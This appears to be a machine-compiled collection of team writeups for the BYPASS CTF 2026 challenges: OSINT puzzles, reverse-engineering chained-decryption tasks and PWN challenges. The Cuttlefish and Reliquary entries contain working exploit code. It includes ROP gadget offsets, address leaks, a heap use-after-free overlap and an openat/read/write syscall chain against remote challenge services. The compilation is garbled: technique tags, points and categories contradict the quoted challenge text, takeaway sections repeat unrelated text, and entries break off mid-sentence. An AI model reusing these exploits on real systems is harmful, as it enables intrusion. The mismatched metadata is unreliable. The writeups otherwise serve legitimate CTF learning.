2. Challenge Description: > Everything at the last checkpoint has a price, and the traders swear the admins are the ones who keep the till. > > Price — You get: > > - 05 — a hint > - 10 — an accur
3. Solution: #### Challenge Overview The challenge presents a payment QR code and a set of clues directing attention to the information already visible in the challenge artwork. The Q
4. Missing Information: The following items would make this writeup fully reproducible: 1. The exact QR-decoding utility and command used. 2. The original image filename and unmodified downloade

## Solve Script / Commands
```python
Decoded payload:
upi://pay?pa=singh.make.me.richh@fam

Remove the family-name prefix:
singh.make.me.richh@fam
^^^^^^
       └─ remove prefix and separator

Remaining handle:
make.me.richh@fam
```

## Verified Flag
```text
BYPASS_CTF{make.me.richh@fam}
```

## Takeaway
The following items would make this writeup fully reproducible: 1. The exact QR-decoding utility and command used. 2. The original image filename and unmodified downloaded image, if different from the supplied image. 3. The exact commands and complete outputs for the metadata and embedded-content checks. 4. The challenge-page URL and any HTML/source or network evidence relevant to the “screen” clue. 5. The challenge-platform response confirming whether `BYPASS_CTF{make.me.richh@fam}` was accepted.

---

### Jackson's Lost Patrol (OSINT)

- **Team:** NotSoSad
- **Category:** OSINT
- **Points:** 150
- **Difficulty:** Medium
- **Techniques:** LSB / Stego, SAT / Z3 Solver

## Objective
Jackson's Lost Patrol embeds a three-stage cartographic puzzle inside an outer PNG container (Jacksons_Lost_Patrol.png). Rather than manually inspecting pixel tiles, an approach-first methodology treats each stage as a mathematically verifiable recovery gate:
Stage 1 (Affine Panels & caPT): Extract the Survey tEXt JSON and caPT ciphertext chunk; invert six 31×31 affine-scrambled panels (mod 31) via anchor colors, match 54 sightings under D4, and decrypt inner.png (1910×1280).
Stage 2 (Atlas Alignment & Dispatch Key): Parse the field-record tEXt chunk in inner.png, align six 11×11 plates (A–F) onto the 96×96 Atlas under D4 satisfying 14/15 range2 distance constraints (AE altered), and Base32-decode the dispatch key.

## Triage & Recon
3.1 Stage 1 — Survey tEXt Chunk, Affine Panels (mod 31) & caPT Decryption
Parsing PNG chunks in Jacksons_Lost_Patrol.png reveals a Survey tEXt JSON chunk and a binary caPT archive. The Survey header defines modulus M = 31, a terrain palette, 5 anchor_colors, and 6 panels (each 31×31). In solve_stage1.py, locating the 5 physical anchor pixels in each panel directly yields the translation (tx, ty) = anchor[0] and the 2×2 affine matrix [[a, b], [c, d]] mod 31 from anchors 1 and 2, verified against anchors 3 and 4.
Inverting (X, Y) = (a*x + b*y + tx, c*x + d*y + ty) mod 31 reconstructs each logical 31×31 terrain grid. Matching all 54 5×5 sighting templates across the 6 panels under all 8 D4 orientations (allowing <= 2 mismatches away from anchor cells) uniquely recovers all 54 [panel, cx, cy] centers. Hashing the compact JSON of centers produces token = SHA256(token_json), which derives key = SHA256(token) to decrypt caPT via HMAC-SHA256 (nonce || u32be(ctr)) + zlib.decompress into inner.png (1910×1280, 310,595 bytes).

## Core Approach
Jackson's Lost Patrol embeds a three-stage cartographic puzzle inside an outer PNG container (Jacksons_Lost_Patrol.png). Rather than manually inspecting pixel tiles, an approach-first methodology treats each stage as a mathematically verifiable recovery gate:
Stage 1 (Affine Panels & caPT): Extract the Survey tEXt JSON and caPT ciphertext chunk; invert six 31×31 affine-scrambled panels (mod 31) via anchor colors, match 54 sightings under D4, and decrypt inner.png (1910×1280).
Stage 2 (Atlas Alignment & Dispatch Key): Parse the field-record tEXt chunk in inner.png, align six 11×11 plates (A–F) onto the 96×96 Atlas under D4 satisfying 14/15 range2 distance constraints (AE altered), and Base32-decode the dispatch key.
Stage 3 (16-Bulletin aSTr Chain): Walk 16 chained aSTr chunks (32 puzzles via chain.py and solvers.py) using SHAKE256('BT' || seq_u32be || prev_answers) XOR + zlib to unlock terminal chunk aSTr[17] (flag.txt).

## Key Steps
1. Approach-First Methodology & Architecture: Jackson's Lost Patrol embeds a three-stage cartographic puzzle inside an outer PNG container (Jacksons_Lost_Patrol.png). Rather than manually inspecting pixel tiles, an approach-fi
2. Step-by-Step Technical Walkthrough: 3.1 Stage 1 — Survey tEXt Chunk, Affine Panels (mod 31) & caPT Decryption
3. Visual Evidence & 3-Stage Pipeline Diagram: Figure 5.1 — Reconstructed 3-Stage Pipeline (Not a Live Capture): Affine Panels, Atlas Alignment & aSTr Chain.

## Verified Flag
```text
BYPASS_CTF{7h3_5n0w_k3p7_0ur_53cr37}
```

## Takeaway
Figure 5.1 — Reconstructed 3-Stage Pipeline (Not a Live Capture): Affine Panels, Atlas Alignment & aSTr Chain.
Figure 5.2 — User-Provided Verification Screenshot showing the confirmed flag.

---

### Overlook Milepost

- **Team:** NotSoSad
- **Category:** OSINT
- **Points:** 150
- **Difficulty:** Hard
- **Techniques:** RSA, Reed-Solomon / ECC, RANSAC, LSB / Stego

## Objective
> A Jackson scout found a marked trail map inside a lookout station beyond the highway. The patrol report contains measurements made from several landmarks, but some readings conflict with one another. The map may still reveal where the missing scouts stopped and what they recovered at those locations. > > Flag format: `BYPASS_CTF{...}` Provided Resources: - Original file: `/home/gulshan-yadav/Downloads/Overlook_Milepost.png` (171,506 bytes; 148×37 8-bit RGB PNG) - Note: Earlier chat uploads (`media_1798377217318_7f2d2123.jpg` and `media_1798377786859_7279d12a.jpg`, SHA-256 `74469de638e806f1d05f7aa4a3f62bcc739a0566e34dae0f1a782acde77a39aa`, 4,958 bytes, 148×37 baseline JPEG) had been re-enco

## Triage & Recon
Analyzed provided OSINT artifacts.

## Core Approach
#### Challenge Overview `Overlook_Milepost.png` is a 148×37 PNG containing four adjacent 37×37 pixel charts plus a 168,789-byte `tEXt` metadata chunk named `Survey`. Solving the four charts yields a SHA-256 native token that unlocks the first page of a 20-page encrypted chain (`notebook`). Each decrypted JSON note presents a self-contained combinatorial, geometric, or data-recovery problem whose exact canonical answer string derives the key for the next page. Page 20 decrypts to the literal flag. #### Tools Used - Linux shell commands: `ls`, `file`, `sha256sum`, `strings`, `find` - Python 3 standard library: `json`, `hashlib`, `hmac`, `struct`, `base64`, `zlib`, `heapq`, `itertools`, `collec

## Key Steps
1. 1. Overlook Milepost: Points: 100 Author: `jasuskixd`
2. Challenge Description: > A Jackson scout found a marked trail map inside a lookout station beyond the highway. The patrol report contains measurements made from several landmarks, but some read
3. Solution: #### Challenge Overview `Overlook_Milepost.png` is a 148×37 PNG containing four adjacent 37×37 pixel charts plus a 168,789-byte `tEXt` metadata chunk named `Survey`. Solv
4. C. Missing Information: 1. Reference PDF: `BYPASS CTF (Online) - OFFICIAL WRITEUP.pdf` was not attached to this conversation or found in the workspace/Downloads directory. 2. Official Challenge 

## Solve Script / Commands
```python
import json, hashlib, hmac, struct, base64, zlib
from pathlib import Path

SCRATCH = Path('/home/gulshan-yadav/.gemini/antigravity/brain/30eaf175-bd2a-4080-ad7b-2d44d7341682/scratch')
SURVEY = json.load(open(SCRATCH / 'survey.json'))
SALT = bytes.fromhex(SURVEY['notebook']['salt'])
PAGES = SURVEY['notebook']['pages']

def decrypt_page(n, prev_answer):
    page = PAGES[n-1]
    assert page['number'] == n
    key = hashlib.sha256(prev_answer.encode('utf-8') + SALT).digest()
    body = base64.b64decode(page['body'])
    stream = bytearray()
    counter = 0
    while len(stream) < len(body):
        stream.extend(hmac.new(key, struct.pack('>HI', n, counter), hashlib.sha256).digest())
        counter += 1
    raw = bytes(b ^ s for b, s in zip(body, stream))
    plain = zlib.decompress(raw)
    assert hashlib.sha256(plain).hexdigest() == page['sha256'], f"sha256 mismatch on page {n}"
    txt = plain.decode('utf-8')
    (SCRATCH / f'page{n}.txt').write_text(txt)
    return txt
```

## Verified Flag
```text
BYPASS_CTF{7h3_r04d_83nd5_70w4rd_h0m3}
```

## Takeaway
1. Reference PDF: `BYPASS CTF (Online) - OFFICIAL WRITEUP.pdf` was not attached to this conversation or found in the workspace/Downloads directory. 2. Official Challenge Category: The prompt for Overlook Milepost did not state the competition category (only title, points `100`, author `jasuskixd`, and description). 4. Other Challenges: This conversation covers only Overlook Milepost. Other challenge folders present in `/mnt/data/GY/Study/MISC/Hackathon/Bypass CTF` (`clockwork_requiem`, `dead_air`, `firefly_pager`, `ladder_tax`, `sable_waypoint`, `silver_lake`, `when_the_network_went_dark`, `Round 1`) were solved or worked on in separate conversations and are not included here. 5. Original PN

---

### Sable Waypoint

- **Team:** NotSoSad
- **Category:** OSINT
- **Points:** 150
- **Difficulty:** Hard
- **Techniques:** Lattice / LLL, RSA, GF(2) / Linear Algebra, Reed-Solomon / ECC

## Objective
> Sable Waypoint > Points: 200 > Author: `jasuskixd` > A Firefly lookout vanished while mapping the ruins beyond Jackson. A salvaged survey is the only record of the route she took. > Flag format: `BYPASS_CTF{...}` Provided Resources: - `Sable_Waypoint.png` (`1,335,404` bytes, `1910×1280` RGB PNG; SHA-256: `d17d88c6272a1f9e4b23a4f56000b9afc782bc604d3ee38a95d9933f14b427d4`) - Originally uploaded to chat as a re-encoded JPEG (`711,398` bytes, SHA-256: `da48d232c3c6045c33db7171f67a20437fe635e275b68534fcff0003d091db47`), which stripped the PNG ancillary chunks required for Stage 2.

## Triage & Recon
Analyzed provided OSINT artifacts.

## Core Approach
#### Challenge Overview Sable Waypoint is a two-stage puzzle disguised as a regional survey image: 1. Stage 1 (Visual Atlas & Plate Alignment): Six rotated/reflected `11×11` colored sub-plates (`A`–`F`) contain numbered waypoints (`01`–`16`). Matching each plate against a `96×96` colored character Atlas yields 3 candidate placements per plate (1 true location + 2 decoys). Disambiguating with the supplied squared Euclidean distance table (`SURVEY R2 - 1 BAD`) recovers a 92-character Base32 string that decodes to a 57-byte `DISPATCH-...` key. 2. Stage 2 (Chained Encrypted PNG Ancillary Archive): The original PNG contains two `tEXt` metadata manifests (`field-record` and `archive-record`) and 5

## Key Steps
1. Challenge Description: > Sable Waypoint > Points: 200 > Author: `jasuskixd` > A Firefly lookout vanished while mapping the ruins beyond Jackson. A salvaged survey is the only record of the rout
2. Solution: #### Challenge Overview Sable Waypoint is a two-stage puzzle disguised as a regional survey image: 1. Stage 1 (Visual Atlas & Plate Alignment): Six rotated/reflected `11×
3. C. Missing Information: 2. Standalone per-record solver scripts: Records `001`–`054` were solved via inline `python3 -c "..."` invocations rather than saved as separate `.py` files on disk (thou

## Solve Script / Commands
```python
import hashlib
import json
import os
import re
import struct
import zlib

PNG_PATH = os.path.join(os.path.dirname(__file__), "Sable_Waypoint.png")
CACHE_DIR = os.path.join(os.path.dirname(__file__), "records")
DISPATCH = "DISPATCH-5F3100691AD21B69D9C9035F8BB05A2953848C23088A9C43"
DOMAIN = b"SW"


def load_astr():
    raw = open(PNG_PATH, "rb").read()
    pos = 8
    chunks = {}
    while pos < len(raw):
        ln = struct.unpack(">I", raw[pos : pos + 4])[0]
        ctype = raw[pos + 4 : pos + 8]
        data = raw[pos + 8 : pos + 8 + ln]
        pos += 12 + ln
        if ctype == b"aSTr":
            seq = struct.unpack(">I", data[:4])[0]
            chunks[seq] = data[4:]
        elif ctype == b"IEND":
            break
    return chunks


def decrypt_record(seq, previous, chunks=None):
    if chunks is None:
        chunks = load_astr()
    ct = chunks[seq]
    key = hashlib.shake_256(DOMAIN + struct.pack(">I", seq) + previous.encode("utf-8")).digest(len(ct))
    pt = bytes(a ^ b for a, b in zip(ct, key))
# ... (truncated for brevity; see full script in repo)
```

## Verified Flag
```text
BYPASS_CTF{sable_waypoint_8b7d50e9025cd3bed12be7d41c92d9e6}
```

## Takeaway
2. Standalone per-record solver scripts: Records `001`–`054` were solved via inline `python3 -c "..."` invocations rather than saved as separate `.py` files on disk (though `chain.py`, all 55 `rec_XXX.html` files, and all 54 `ans_XXX.txt` files are preserved on disk for full verification/reproducibility). 3. Final consolidation: The workspace root already contains an existing `BYPASS_CTF_2026_Recovered_Writeups.md` documenting a separate challenge (`WLF Roll Call`). That file was intentionally left untouched; merge this document with it (and any other recovered challenge writeups) when building the final team submission.

---

### The Forgotten Supply Cache

- **Team:** NotSoSad
- **Category:** OSINT
- **Points:** 200
- **Difficulty:** Hard
- **Techniques:** Heap / ROP Pwn, Geolocation / OSINT

## Objective
The Forgotten Supply Cache challenges the analyst to geolocate a stripped 1920×543 street-level JPEG photograph containing zero EXIF, XMP, APP, or COM metadata and zero trailing bytes. Because metadata-based pivoting yields nothing, geolocation relies entirely on visual micro-clues: specifically, a vertically inverted reflection on a parked car roof revealing storefront signage ('Salad Box', door number '44'), an adjacent 'Pret A Manger' at 100 Church St, and a Park Place subway entrance. Cross-referencing OpenStreetMap (OSM), NYC GeoSearch, and KartaView 360° street imagery triangulates the exact camera/cache vantage along Park Place, NYC, identifying 7-Eleven as the target storefront.

## Triage & Recon
Read-only binary triage confirms the JPEG has been thoroughly scrubbed prior to release: no APP1 (EXIF/XMP), no APP13 (IPTC), no COM comments, and no post-EOI (0xFFD9) appended payload.

## Core Approach
4.1 Car-Roof Reflection Inversion
Inspecting specular reflections across the roof of a parked vehicle in the foreground reveals mirrored storefront lettering and building numbers. Applying a vertical flip (ImageOps.flip) restores upright readability, exposing 'Salad Box' at street number 44.
4.2 Multi-Source NYC Triangulation (OSM, NYC GeoSearch, KartaView 360°)

## Key Steps
1. Executive Summary & Threat/Puzzle Model: The Forgotten Supply Cache challenges the analyst to geolocate a stripped 1920×543 street-level JPEG photograph containing zero EXIF, XMP, APP, or COM metadata and zero trailing by
2. Artifact Triage & Container/Filesystem Forensics: Read-only binary triage confirms the JPEG has been thoroughly scrubbed prior to release: no APP1 (EXIF/XMP), no APP13 (IPTC), no COM comments, and no post-EOI (0xFFD9) appended pay
3. Step-by-Step Technical Walkthrough: 4.1 Car-Roof Reflection Inversion
4. Visual Evidence & Screenshot Integration: Figure 5.1 — Original Challenge Image (1920×543 JPEG, zero APP/EXIF/XMP/COM segments, zero trailing bytes).
5. Remediation & Defensive Takeaways: Reflective Surface OPSEC: Scrubbing EXIF metadata is insufficient for OPSEC; glossy surfaces (car roofs, windows, sunglasses) frequently preserve readable reflections of opposite-s

## Verified Flag
```text
BYPASS_CTF{7_eleven}
```

## Takeaway
Reflective Surface OPSEC: Scrubbing EXIF metadata is insufficient for OPSEC; glossy surfaces (car roofs, windows, sunglasses) frequently preserve readable reflections of opposite-side signage.
Visual Sanitization: Crop or blur background architectural markers, street numbers, and transit entrances before publishing sensitive imagery.

---

## PWN

### Cuttlefish

- **Team:** NotSoSad
- **Category:** PWN
- **Points:** 150
- **Difficulty:** Hard
- **Techniques:** RSA, Heap / ROP Pwn

## Objective
> A small virtual machine runs whatever program you feed it. Read the flag from `/flag.txt` on the server. > > `nc 20.207.193.56 9103` Category: Pwn / Reverse Engineering Points: 100 Author: `devjr` Provided Resources: - `cuttlefish-handout.tar.gz` (1.1 MB) — contained the VM binary and matching libc - Challenge service: `nc 20.207.193.56 9103`

## Triage & Recon
Analyzed provided PWN artifacts.

## Core Approach
#### Challenge Overview The challenge exposes a custom bytecode virtual machine over a TCP socket. The VM accepts an attacker-supplied program, executes it, and then allows limited interaction via the VM's own `READ`/`PRINT` opcodes. The objective was to read `/flag.txt` on the remote host and exfiltrate its contents through the socket. #### Tools Used - Python 3 - `pwntools` - Custom VM bytecode assembler (`asm.py`, written for this challenge) - Custom exploit driver (`remote_exploit.py`, written for this challenge) #### Initial Observations Inspection of the VM binary from the handout showed two pairs of memory-access opcodes: - `LOAD` (`0x20`) / `STORE` (`0x21`) — operate on a memory inde

## Key Steps
1. Challenge Description: > A small virtual machine runs whatever program you feed it. Read the flag from `/flag.txt` on the server. > > `nc 20.207.193.56 9103` Category: Pwn / Reverse Engineering
2. Solution: #### Challenge Overview The challenge exposes a custom bytecode virtual machine over a TCP socket. The VM accepts an attacker-supplied program, executes it, and then allo

## Solve Script / Commands
```python
import sys, struct, time
sys.path.insert(0,'.')
from asm import *
from pwn import *

context.log_level = 'info'

POP_RDI     = 0x2a3e5
POP_RSI     = 0x2be51
POP_RDX_RBX = 0x90399
POP_RAX     = 0x45e40
SYSCALL_RET = 0x91206
XCHG_EDI_EAX = 0x164e3e

BIN_LEAK_IDX  = 38
LIBC_LEAK_IDX = 45
RETADDR_IDX   = 39

def build_program():
    prog = b''
    for idx in (BIN_LEAK_IDX, LIBC_LEAK_IDX):
        prog += LOAD_IMM(0, idx)
        prog += LOAD_IND(1, 0)
        prog += PRINT(1)
    n_slots = 44
    for i in range(n_slots):
        idx = RETADDR_IDX + i
        prog += LOAD_IMM(0, idx)
        prog += READ(1)
        prog += STORE_IND(0, 1)
    return prog, n_slots

def main():
    prog, n_slots = build_program()
    assert len(prog) <= 2048, len(prog)

# ... (truncated for brevity; see full script in repo)
```

## Verified Flag
```text
BYPASS_CTF{ink_vm_r4w_curs0r_oob_st4ck_r0p_f93cff54}
```

## Takeaway
Verified flag extraction for Cuttlefish.

---

### Reliquary

- **Team:** NotSoSad
- **Category:** PWN
- **Points:** 150
- **Difficulty:** Hard
- **Techniques:** RSA, ELF / Binary RE, Heap / ROP Pwn, SAT / Z3 Solver

## Objective
Exact original challenge description: Unavailable in the recovered conversation and files. Recovered identifiers: - Challenge name: `Reliquary` (supported by the working directory and remote executable name). - Working directory: `~/ctf/reliquary/reliquary` - Remote service: `20.207.193.56:9101` - Remote process name: `/reliquary` - Service prompt: `> the doors close.` - Points, author and exact platform category metadata: Unavailable. Provided Resources: - A local challenge directory containing `reliquary`, `libc.so.6`, and `ld-linux-x86-64.so.2`. - Remote TCP service at `20.207.193.56:9101`. - `exploit.py` was created and iteratively modified in the local working directory. The full final 

## Triage & Recon
Analyzed provided PWN artifacts.

## Core Approach
Challenge: Reliquary Category: Pwn / Binary Exploitation (inferred from the exploit) Remote: `20.207.193.56:9101` Working directory: `~/ctf/reliquary/reliquary` Status: Solved; remote service returned the flag. Platform submission/acceptance evidence was not recovered.

## Key Steps
1. BYPASS CTF 2026 — Reliquary Solution Writeup: Challenge: Reliquary Category: Pwn / Binary Exploitation (inferred from the exploit) Remote: `20.207.193.56:9101` Working directory: `~/ctf/reliquary/reliquary` Status: S
2. Challenge Description: Exact original challenge description: Unavailable in the recovered conversation and files. Recovered identifiers: - Challenge name: `Reliquary` (supported by the working 
3. Solution: #### Challenge Overview The target was a menu-driven x86-64 ELF using a custom slab allocator. A stale metadata pointer and double-free behavior allowed overlapping alloc
4. Allocator overlap: forge(1, b"A") discard(0) forge(16, p64(0) + p64(48))
5. PIE leak: leak = inspect(0, 48) meta_ptr = u64(leak[16:24]) pie = meta_ptr - 0x40e0

## Solve Script / Commands
```python
# Allocator overlap
forge(1, b"A")
discard(0)
forge(16, p64(0) + p64(48))

# PIE leak
leak = inspect(0, 48)
meta_ptr = u64(leak[16:24])
pie = meta_ptr - 0x40e0

# libc leak
read_got = pie + 0x3fb8
read_addr = u64(readmem(read_got, 8))
libc.address = read_addr - libc.symbols["read"]

# Final ROP syscall sequence
q(G["ret"])
q(G["pop_rax"], 257)                    # openat
q(G["pop_rdi"], (-100) & 0xffffffffffffffff)
q(G["pop_rsi"], path_addr)
q(G["pop_rdx_r12"], 0, 0)
q(G["syscall"])
q(G["rax_to_rdi"])                    # returned file descriptor -> rdi
q(G["pop_rax"], 0)                     # read
q(G["pop_rsi"], buf_addr)
q(G["pop_rdx_r12"], 4096, 0)
q(G["syscall"])
q(G["pop_rax"], 1)                     # write
q(G["pop_rdi"], 1)
q(G["pop_rsi"], buf_addr)
q(G["pop_rdx_r12"], 4096, 0)
q(G["syscall"])
q(G["pop_rax"], 60)                    # exit
q(G["pop_rdi"], 0)
q(G["syscall"])
```

## Verified Flag
```text
BYPASS_CTF{sl4b_uaf_d3r1v3d_l34ks_orw_345b817a}
```

## Takeaway
q(G["ret"]) q(G["pop_rax"], 257)                    # openat q(G["pop_rdi"], (-100) & 0xffffffffffffffff) q(G["pop_rsi"], path_addr) q(G["pop_rdx_r12"], 0, 0) q(G["syscall"]) q(G["rax_to_rdi"])                    # returned file descriptor -> rdi q(G["pop_rax"], 0)                     # read q(G["pop_rsi"], buf_addr) q(G["pop_rdx_r12"], 4096, 0) q(G["syscall"]) q(G["pop_rax"], 1)                     # write q(G["pop_rdi"], 1) q(G["pop_rsi"], buf_addr) q(G["pop_rdx_r12"], 4096, 0) q(G["syscall"]) q(G["pop_rax"], 60)                    # exit q(G["pop_rdi"], 0) q(G["syscall"]) text BYPASS_CTF{sl4b_uaf_d3r1v3d_l34ks_orw_345b817a} ``` Evidence: `Pasted text(20261227-013122).txt` contains the fin

---

## Reverse Engineering

### Clockwork Requiem

- **Team:** NotSoSad
- **Category:** Reverse Engineering
- **Points:** 150
- **Difficulty:** Hard
- **Techniques:** Lattice / LLL, RSA, GF(2) / Linear Algebra, Reed-Solomon / ECC

## Objective
> A salvaged FEDRA terminal bears the remnants of a final evacuation order. Whatever happened afterward remains buried in history. > > Flag format: `BYPASS_CTF{...}` Provided Resources:

## Triage & Recon
Analyzed provided Reverse Engineering artifacts.

## Core Approach
> > File Note: An existing `BYPASS_CTF_2026_Recovered_Writeups.md` for a different challenge (Overlook Milepost) is already present in the workspace root and was left untouched. This file is saved separately in the conversation artifact directory.

## Key Steps
1. BYPASS CTF 2026 — Solution Recovery and Technical Writeup: > > File Note: An existing `BYPASS_CTF_2026_Recovered_Writeups.md` for a different challenge (Overlook Milepost) is already present in the workspace root and was left unt
2. 1. Clockwork Requiem: Points: 250 Author: `jasuskixd`
3. Challenge Description: > A salvaged FEDRA terminal bears the remnants of a final evacuation order. Whatever happened afterward remains buried in history. > > Flag format: `BYPASS_CTF{...}` Prov
4. Solution: #### Challenge Overview `Clockwork_Requiem.cvm` is a custom `CVM3` binary container holding a reversible 80-cell byte virtual machine (`HEAD`, `ASMB`, `TRCE`, `PROG`, `TE
5. C. Missing Information: 1. Official challenge category: Not included in the challenge prompt; categorized provisionally as Reverse Engineering / Cryptography based on challenge content. 2. Refer

## Solve Script / Commands
```python
import struct, hashlib, zlib, json

with open("/mnt/data/GY/Study/MISC/Hackathon/Bypass CTF/clockwork_requiem/Clockwork_Requiem.cvm", "rb") as f:
    _data = f.read()

_pos = 4
CHUNKS = {}
while _pos + 8 <= len(_data):
    _tag = _data[_pos:_pos+4].decode()
    _ln = struct.unpack(">I", _data[_pos+4:_pos+8])[0]
    CHUNKS[_tag] = _data[_pos+8:_pos+8+_ln]
    _pos += 8 + _ln

_arcv = CHUNKS["ARCV"]
RECS = []
_p = 0
while _p < len(_arcv):
    _ln = struct.unpack(">I", _arcv[_p:_p+4])[0]
    RECS.append(_arcv[_p+4:_p+4+_ln])
    _p += 4 + _ln

INIT = "DISPATCH-9927B37413FDF6BD03939E75862524944384AA9E80D74667"

def open_rec_raw(seq, prev_str):
    ct = RECS[seq - 1]
    seed = b"CR" + struct.pack(">I", seq) + prev_str.encode("utf-8")
    ks = hashlib.shake_256(seed).digest(len(ct))
    pt = bytes(a ^ b for a, b in zip(ct, ks))
    return zlib.decompress(pt)

def open_rec(seq, prev_str):
    raw = open_rec_raw(seq, prev_str)
    if raw[:4] != b"CVM4":
        return [("RAW", raw)]
    tp = 4
    items = []
# ... (truncated for brevity; see full script in repo)
```

## Verified Flag
```text
BYPASS_CTF{clockwork_requiem_f38c7f1ac5e4b2e2c79f95b27d2120c6}
```

## Takeaway
1. Official challenge category: Not included in the challenge prompt; categorized provisionally as Reverse Engineering / Cryptography based on challenge content. 2. Reference PDF: `BYPASS CTF (Online) - OFFICIAL WRITEUP.pdf` was not attached to this conversation, so formatting follows the inline specification in the request. 4. Workspace copy of challenge binary: After a server restart, `clockwork_requiem/Clockwork_Requiem.cvm` is no longer present in the workspace root (the original upload was accessed from the conversation `.user_uploaded/` directory, and the full solver scripts remain in the conversation scratch directory). 5. Truncated console outputs for Records 1–41: Some intermediate 

---

### Hollow Automation

- **Team:** NotSoSad
- **Category:** Reverse Engineering
- **Points:** 150
- **Difficulty:** Hard
- **Techniques:** Lattice / LLL, GF(2) / Linear Algebra, RANSAC, DSP / Audio

## Objective
Original platform flavor text was not included in the handoff prompt; available metadata: - Challenge: Hollow Automaton - Points: 200 - Author: `jasuskixd` - Category: Reverse Engineering / custom VM / chained archive - Flag format: `BYPASS_CTF{...}` Provided Resources: - Size: `1,652,222` bytes - SHA-256: `e5a325ed1089b3e9e2927204c48e75c6ab91757819d1a756479a1d3731184ecd` - Reverse-engineering handoff document summarizing prior progress through record 20 and partial record 21.

## Triage & Recon
Analyzed provided Reverse Engineering artifacts.

## Core Approach
#### Challenge Overview `Hollow_Automaton.cvm` is a custom `CVM3HEAD` container that embeds: 1. A primary 80-cell byte VM (`ASMB`, `TRCE`, `PROG`, `TERM`) whose initial state contains a CRC32-protected dispatch string. 2. A 55-record chained archive (`ARCI` manifest and `ARCV` ciphertext stream). Records 1–54 each decrypt to a `zlib`-compressed multi-TLV `CVM4` bundle containing two `SPEC`/`DATA` puzzle pairs; record 55 decrypts directly to the UTF-8 flag. The key for record $n$ (1-based) is generated from `SHAKE-256("HA"  previous_utf8)`, where `previous` is the recovered dispatch string for record 1 and the canonical answer of record $n-1$ (its two puzzle answers joined by a single LF) for

## Key Steps
1. Challenge Description: Original platform flavor text was not included in the handoff prompt; available metadata: - Challenge: Hollow Automaton - Points: 200 - Author: `jasuskixd` - Category: Re
2. Solution: #### Challenge Overview `Hollow_Automaton.cvm` is a custom `CVM3HEAD` container that embeds: 1. A primary 80-cell byte VM (`ASMB`, `TRCE`, `PROG`, `TERM`) whose initial s
3. Key derivation & record unwrapping from ha/chain.py: def unwrap_record(seq, previous, arcv_list=None): if arcv_list is None: arcv_list = parse_arcv(parse_sections()["ARCV"]) ct = arcv_list[seq - 1] h_in = b"HA" + struct.pac
4. ARCV count: 55: text === RECORD 55 UNWRAPPED! === BYPASS_CTF{hollow_automaton_02be89f94ee7acaa85671ca7c3b50e9f} ``` Flag: `BYPASS_CTF{hollow_automaton_02be89f94ee7acaa85671ca7c3b50e9f}`

## Solve Script / Commands
```python
# Key derivation & record unwrapping from ha/chain.py
def unwrap_record(seq, previous, arcv_list=None):
    if arcv_list is None:
        arcv_list = parse_arcv(parse_sections()["ARCV"])
    ct = arcv_list[seq - 1]
    h_in = b"HA" + struct.pack(">I", seq) + previous.encode("utf-8")
    ks = hashlib.shake_256(h_in).digest(len(ct))
    pt_comp = bytes(a ^ b for a, b in zip(ct, ks))
    raw = zlib.decompress(pt_comp)
    items = parse_cvm4(raw)
    return items
```

## Verified Flag
```text
BYPASS_CTF{hollow_automaton_02be89f94ee7acaa85671ca7c3b50e9f}
```

## Takeaway
text === RECORD 55 UNWRAPPED! === BYPASS_CTF{hollow_automaton_02be89f94ee7acaa85671ca7c3b50e9f} ``` Flag: `BYPASS_CTF{hollow_automaton_02be89f94ee7acaa85671ca7c3b50e9f}`

---

### Jackson Gatekeeper

- **Team:** NotSoSad
- **Category:** Reverse Engineering
- **Points:** 100
- **Difficulty:** Easy
- **Techniques:** RSA, GF(2) / Linear Algebra, RANSAC, Heap / ROP Pwn

## Objective
> The control unit from Jackson’s old gate has stopped responding to its operators. Its surviving diagnostics include examples of the controller interpreting unfamiliar instructions. Tommy believes the device stored more than the usual entry and exit records; restoring its intended program behavior may reveal what it remembered. > > Flag format: BYPASS_CTF{...} Metadata: 100 points, Author: `jasuskixd`. Provided Resources: - Size: `223,083` bytes - SHA-256: `3fb12de83dc32dc2c4e8b365288de2172f8d942a3291f33219722003d68baeaa`

## Triage & Recon
Analyzed provided Reverse Engineering artifacts.

## Core Approach
#### Challenge Overview `Jackson_Gatekeeper.bin` is a `JGATE4` container combining: 1. A 16-bit stack-and-register VM bytecode stream (`7,200` bytes) split across 5 modules / 20 programs, where each module has its own unknown permutation of 16 opcodes (`PUSH`, `LOAD`, `SAVE`, `ADD`, `SUB`, `XOR`, `AND`, `OR`, `ROT`, `DUP`, `SWAP`, `DROP`, `MUL`, `NEG`, `SELECT`, `JNZ`). 2. A 21-page encrypted notebook (`notebook.pages`). Pages 1–20 are single-puzzle JSON payloads verified by per-page SHA-256; page 21 is the literal flag. #### Tools Used - `python3` (standard library: `base64`, `hashlib`, `hmac`, `json`, `struct`, `zlib`, `itertools`, `collections`, `random`) - Python packages: `numpy` - `gcc

## Key Steps
1. Challenge Description: > The control unit from Jackson’s old gate has stopped responding to its operators. Its surviving diagnostics include examples of the controller interpreting unfamiliar i
2. Solution: #### Challenge Overview `Jackson_Gatekeeper.bin` is a `JGATE4` container combining: 1. A 16-bit stack-and-register VM bytecode stream (`7,200` bytes) split across 5 modul
3. Key derivation & page decryption from jg/chain.py: def unwrap_page(doc, num, prev_answer): salt = bytes.fromhex(doc["notebook"]["salt"]) page = doc["notebook"]["pages"][num - 1] ct = base64.b64decode(page["body"]) key = h
4. VM SOLVED! 20 programs, token=36a03859e1ba77603d20912c10459768954a942d8751f89c2588959d49616e21: text === PAGE 21 (FLAG) === BYPASS_CTF{7h3_l47ch_k3p7_175_pr0m153} ``` Flag: `BYPASS_CTF{7h3_l47ch_k3p7_175_pr0m153}`

## Solve Script / Commands
```python
# Key derivation & page decryption from jg/chain.py
def unwrap_page(doc, num, prev_answer):
    salt = bytes.fromhex(doc["notebook"]["salt"])
    page = doc["notebook"]["pages"][num - 1]
    ct = base64.b64decode(page["body"])
    key = hashlib.sha256(prev_answer.encode("utf-8") + salt).digest()
    ks = bytearray()
    ctr = 0
    while len(ks) < len(ct):
        ks.extend(hmac.new(key, struct.pack(">HI", num, ctr), hashlib.sha256).digest())
        ctr += 1
    pt = zlib.decompress(bytes(a ^ b for a, b in zip(ct, ks[: len(ct)])))
    assert hashlib.sha256(pt).hexdigest() == page["sha256"]
    return pt.decode("utf-8")
```

## Verified Flag
```text
BYPASS_CTF{7h3_l47ch_k3p7_175_pr0m153}
```

## Takeaway
text === PAGE 21 (FLAG) === BYPASS_CTF{7h3_l47ch_k3p7_175_pr0m153} ``` Flag: `BYPASS_CTF{7h3_l47ch_k3p7_175_pr0m153}`

---

### Pittsburgh Checkpoint

